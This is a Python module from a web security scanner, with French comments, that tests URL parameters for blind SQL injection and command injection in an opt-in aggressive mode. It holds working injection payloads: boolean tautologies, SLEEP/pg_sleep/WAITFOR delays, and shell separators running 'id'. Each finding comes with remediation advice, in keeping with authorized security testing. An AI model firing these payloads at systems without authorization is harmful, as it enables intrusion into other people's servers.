"""Tests actifs intrusifs (mais non destructifs) : SQLi aveugle (booléenne et temporelle) et
injection de commande. DÉSACTIVÉ par défaut : ne s'exécute qu'avec --aggressive (ou l'option
GUI correspondante), car ces tests sont bruyants et augmentent la charge du serveur.

Tout reste en LECTURE : SELECT/SLEEP et commandes de pause/id uniquement, aucune écriture ni
suppression de données. À n'utiliser que sur un site que vous êtes autorisé à tester.
"""
from __future__ import annotations

import re
import time
from urllib.parse import parse_qsl, urlparse

from ..models import Finding
from .injection import _targets, _with_param

CAT = "Injections avancées (agressif)"

# SQLi booléenne : (suffixe VRAI, suffixe FAUX). La valeur d'origine est préfixée.
BOOL_PAIRS = [
    (" AND 1=1", " AND 1=2"),
    ("' AND '1'='1", "' AND '1'='2"),
    ("\" AND \"1\"=\"1", "\" AND \"1\"=\"2"),
    (") AND (1=1", ") AND (1=2"),
]
# SQLi temporelle : payloads par SGBD (pause ~ DELAY secondes).
def _time_sql(delay: int):
    return [
        f"' AND SLEEP({delay})-- -",
        f"'; SELECT pg_sleep({delay})-- -",
        f"' AND (SELECT 1 FROM (SELECT SLEEP({delay}))x)-- -",
        f"1) WAITFOR DELAY '0:0:{delay}'-- -",
        f";SELECT pg_sleep({delay})",
    ]
# Injection de commande : sortie (`id`) et temporelle (`sleep`).
CMD_OUTPUT = [";id", "|id", "&&id", "`id`", "$(id)", "%0aid"]
UID_RE = re.compile(r"uid=\d+\(")


def _similar(a: str, b: str) -> float:
    """Similarité grossière et rapide (ratio de longueur + présence de marqueurs communs)."""
    if not a and not b:
        return 1.0
    la, lb = len(a), len(b)
    return min(la, lb) / max(1, max(la, lb))


def run(ctx) -> list[Finding]:
    if not ctx.options.get("aggressive"):
        return []
    out: list[Finding] = []
    delay = int(ctx.options.get("sql_delay", 4))
    limit = int(ctx.options.get("max_params", 20))
    targets = _targets(ctx, limit)
    reported: set = set()

    for url, param in targets:
        path = urlparse(url).path
        orig = dict(parse_qsl(urlparse(url).query)).get(param, "1")

        # 1) SQLi booléenne en aveugle.
        if ("BOOL", path, param) not in reported:
            try:
                base = ctx.client.get(url).text
            except Exception:
                base = None
            if base is not None:
                for t_suf, f_suf in BOOL_PAIRS:
                    try:
                        rt = ctx.client.get(_with_param(url, param, orig + t_suf)).text
                        rf = ctx.client.get(_with_param(url, param, orig + f_suf)).text
                    except Exception:
                        continue
                    # VRAI ressemble à la page normale, FAUX en diffère nettement.
                    if _similar(base, rt) > 0.95 and _similar(rt, rf) < 0.85 and rt != rf:
                        reported.add(("BOOL", path, param))
                        out.append(Finding("AGG-SQLI-BOOL", f"Injection SQL aveugle booléenne (paramètre « {param} »)", "critical", CAT,
                                           "Une condition vraie et une condition fausse injectées dans le paramètre produisent "
                                           "des réponses différentes : la valeur est interprétée comme du SQL. Un attaquant peut "
                                           "extraire la base caractère par caractère (ex. avec sqlmap), sans message d'erreur.",
                                           "Utiliser exclusivement des requêtes préparées / paramétrées, valider les entrées et "
                                           "appliquer le moindre privilège à la base.",
                                           evidence=f"VRAI : {param}={orig}{t_suf} (page normale)\nFAUX : {param}={orig}{f_suf} (page différente)",
                                           url=url,
                                           references=["https://cheatsheetseries.owasp.org/cheatsheets/SQL_Injection_Prevention_Cheat_Sheet.html"]))
                        break

        # 2) SQLi temporelle en aveugle.
        if ("TIME", path, param) not in reported:
            try:
                t0 = time.monotonic(); ctx.client.get(url); normal = time.monotonic() - t0
            except Exception:
                normal = 1.0
            for payload in _time_sql(delay):
                try:
                    t0 = time.monotonic()
                    ctx.client.get(_with_param(url, param, orig + payload))
                    elapsed = time.monotonic() - t0
                except Exception:
                    continue
                if elapsed >= delay + max(0.0, normal) - 0.5:
                    # Confirmation : un délai plus court doit répondre plus vite (évite une lenteur fortuite).
                    try:
                        t0 = time.monotonic()
                        ctx.client.get(_with_param(url, param, orig + payload.replace(str(delay), "0")))
                        quick = time.monotonic() - t0
                    except Exception:
                        quick = 0.0
                    if quick < delay - 1:
                        reported.add(("TIME", path, param))
                        out.append(Finding("AGG-SQLI-TIME", f"Injection SQL aveugle temporelle (paramètre « {param} »)", "critical", CAT,
                                           f"Une charge de temporisation (pause SQL de {delay}s) injectée dans le paramètre "
                                           "retarde la réponse d'autant : la requête SQL exécute l'instruction injectée. "
                                           "Exploitable pour extraire toute la base, même sans aucune sortie visible.",
                                           "Requêtes préparées / paramétrées, validation des entrées, moindre privilège.",
                                           evidence=f"{param}={orig}{payload}\nRéponse en {elapsed:.1f}s (normale ~{normal:.1f}s)",
                                           url=url,
                                           references=["https://cheatsheetseries.owasp.org/cheatsheets/SQL_Injection_Prevention_Cheat_Sheet.html"]))
                        break

        # 3) Injection de commande (sortie de « id »).
        if ("CMD", path, param) not in reported:
            for payload in CMD_OUTPUT:
                try:
                    r = ctx.client.get(_with_param(url, param, orig + payload))
                except Exception:
                    continue
                if UID_RE.search(r.text):
                    reported.add(("CMD", path, param))
                    m = UID_RE.search(r.text)
                    out.append(Finding("AGG-CMDI", f"Injection de commande système (paramètre « {param} »)", "critical", CAT,
                                       "La sortie de la commande « id » apparaît dans la réponse : le paramètre est passé à un "
                                       "interpréteur de commandes. Un attaquant exécute des commandes arbitraires sur le serveur "
                                       "(contrôle total de la machine).",
                                       "Ne jamais passer d'entrée utilisateur à un shell : utiliser les API du langage (pas de "
                                       "system()/exec() avec concaténation), une liste blanche stricte, et exécuter sans shell "
                                       "(ex. subprocess avec une liste d'arguments, shell=False).",
                                       evidence=f"{param}={orig}{payload}\n{r.text[max(0, m.start() - 10): m.end() + 60]}",
                                       url=url,
                                       references=["https://owasp.org/www-community/attacks/Command_Injection"]))
                    break

    out.append(Finding("AGG-SUMMARY", "Couverture des tests agressifs", "info", CAT,
                       f"{len(targets)} paramètre(s) testé(s) en mode agressif : SQLi booléenne et temporelle, injection de "
                       "commande. Ces tests sont bruyants ; relancez éventuellement avec nuclei/sqlmap pour une couverture complète.",
                       evidence="\n".join(f"{urlparse(u).path} ?{p}" for u, p in targets[:30])))
    return out
